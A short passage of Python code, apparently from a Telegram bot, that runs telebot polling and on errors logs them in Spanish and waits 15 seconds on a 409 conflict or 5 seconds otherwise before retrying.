            app_telebot.polling(none_stop=True, interval=0, timeout=20)
        except Exception as exc:
            err_str = str(exc)
            logger.error("Error en polling de Telegram: %s", err_str)
            if "409" in err_str or "Conflict" in err_str:
                time.sleep(15)
            else:
                time.sleep(5)
